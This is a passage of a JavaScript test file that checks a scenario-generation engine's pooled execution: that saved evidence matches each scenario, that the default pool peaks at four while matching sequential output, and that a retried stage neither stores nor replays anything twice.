    expect(pooled.evidence.saved.map((c) => c.scenarioId)).toEqual(scenarios.map((s) => s.id));
    expect(pooled.evidence.saved.every((c) => c.state === 'proposed' && c.selfCheck.status === 'passed')).toBe(true);

    // Without a configured size the engine's default execution pool applies.
    const byDefault = await generateWith(undefined);
    expect(byDefault.stats.peak).toBe(4);
    expect(shape(byDefault)).toEqual(shape(sequential));

    // A retried stage stores nothing twice and replays nothing again.
    expect(await pooled.again()).toBe(0);
    expect(pooled.evidence.saved).toHaveLength(7);
    expect(new Set(pooled.evidence.saved.map((c) => c.scenarioId)).size).toBe(7);
    expect(pooled.browser.requests).toHaveLength(7);
  });
});
